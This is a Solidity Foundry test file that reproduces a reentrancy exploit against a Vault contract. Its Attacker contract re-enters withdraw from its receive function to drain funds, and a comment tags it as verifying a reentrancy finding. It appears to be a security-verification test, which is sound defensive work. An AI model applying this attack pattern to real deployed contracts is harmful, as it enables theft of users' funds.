// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import {Vault} from "../src/Vault.sol";

contract Attacker {
    Vault public target;
    uint256 public rounds;
    constructor(Vault t) { target = t; }
    function attack() external payable { target.deposit{value: msg.value}(); target.withdraw(); }
    receive() external payable {
        if (address(target).balance >= 1 ether && rounds < 5) { rounds++; target.withdraw(); }
    }
}

contract VaultExploitTest is Test {
    // A project-supplied exploit test. It PASSES only if the vulnerability is reproduced.
    // defisentinel:verifies sol.reentrancy-eth Vault.withdraw
    function testExploitReentrancy() public {
        Vault v = new Vault();
        vm.deal(address(0xA11CE), 10 ether);
        vm.prank(address(0xA11CE));
        v.deposit{value: 10 ether}();
        Attacker a = new Attacker(v);
        a.attack{value: 1 ether}();
        assertGt(address(a).balance, 1 ether);
    }
}
